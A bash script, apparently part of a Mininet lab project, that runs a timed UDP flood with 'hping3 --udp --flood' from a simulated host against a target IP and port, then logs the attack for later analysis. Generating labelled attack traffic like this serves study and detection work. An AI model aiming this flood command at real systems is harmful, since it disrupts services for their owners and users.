#!/usr/bin/env bash
# Phase 9: UDP flood attack
# Expected Mininet usage:
#   mininet> h6 bash attacks/run_udp_flood.sh
#
# Optional overrides:
#   TARGET_IP=10.0.2.10 TARGET_PORT=53 DURATION=10 h6 bash attacks/run_udp_flood.sh

set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
source "$SCRIPT_DIR/common_attack_utils.sh"

ATTACK_TYPE="UDP_FLOOD"
SOURCE_HOST="${SOURCE_HOST:-h6}"
SOURCE_IP="${SOURCE_IP:-$(get_source_ip)}"
TARGET_HOST="${TARGET_HOST:-h3}"
TARGET_IP="${TARGET_IP:-10.0.2.10}"
TARGET_PORT="${TARGET_PORT:-53}"
DURATION="${DURATION:-10}"

require_tool hping3
ensure_attack_log

START_TIME="$(date -Iseconds)"
echo "[PHASE 9] Starting $ATTACK_TYPE from $SOURCE_HOST($SOURCE_IP) to $TARGET_HOST($TARGET_IP:$TARGET_PORT) for ${DURATION}s"

set +e
run_with_timeout "$DURATION" hping3 --udp --flood -p "$TARGET_PORT" "$TARGET_IP" >/dev/null 2>&1
STATUS=$?
set -e

END_TIME="$(date -Iseconds)"
NOTES="Command: hping3 --udp --flood -p $TARGET_PORT $TARGET_IP; duration=${DURATION}s; exit_status=$STATUS"
append_attack_log "$ATTACK_TYPE" "$SOURCE_HOST" "$SOURCE_IP" "$TARGET_HOST" "$TARGET_IP" "$TARGET_PORT" "$START_TIME" "$END_TIME" "$NOTES"

echo "[PHASE 9] Completed $ATTACK_TYPE. Logged to $LOG_FILE"
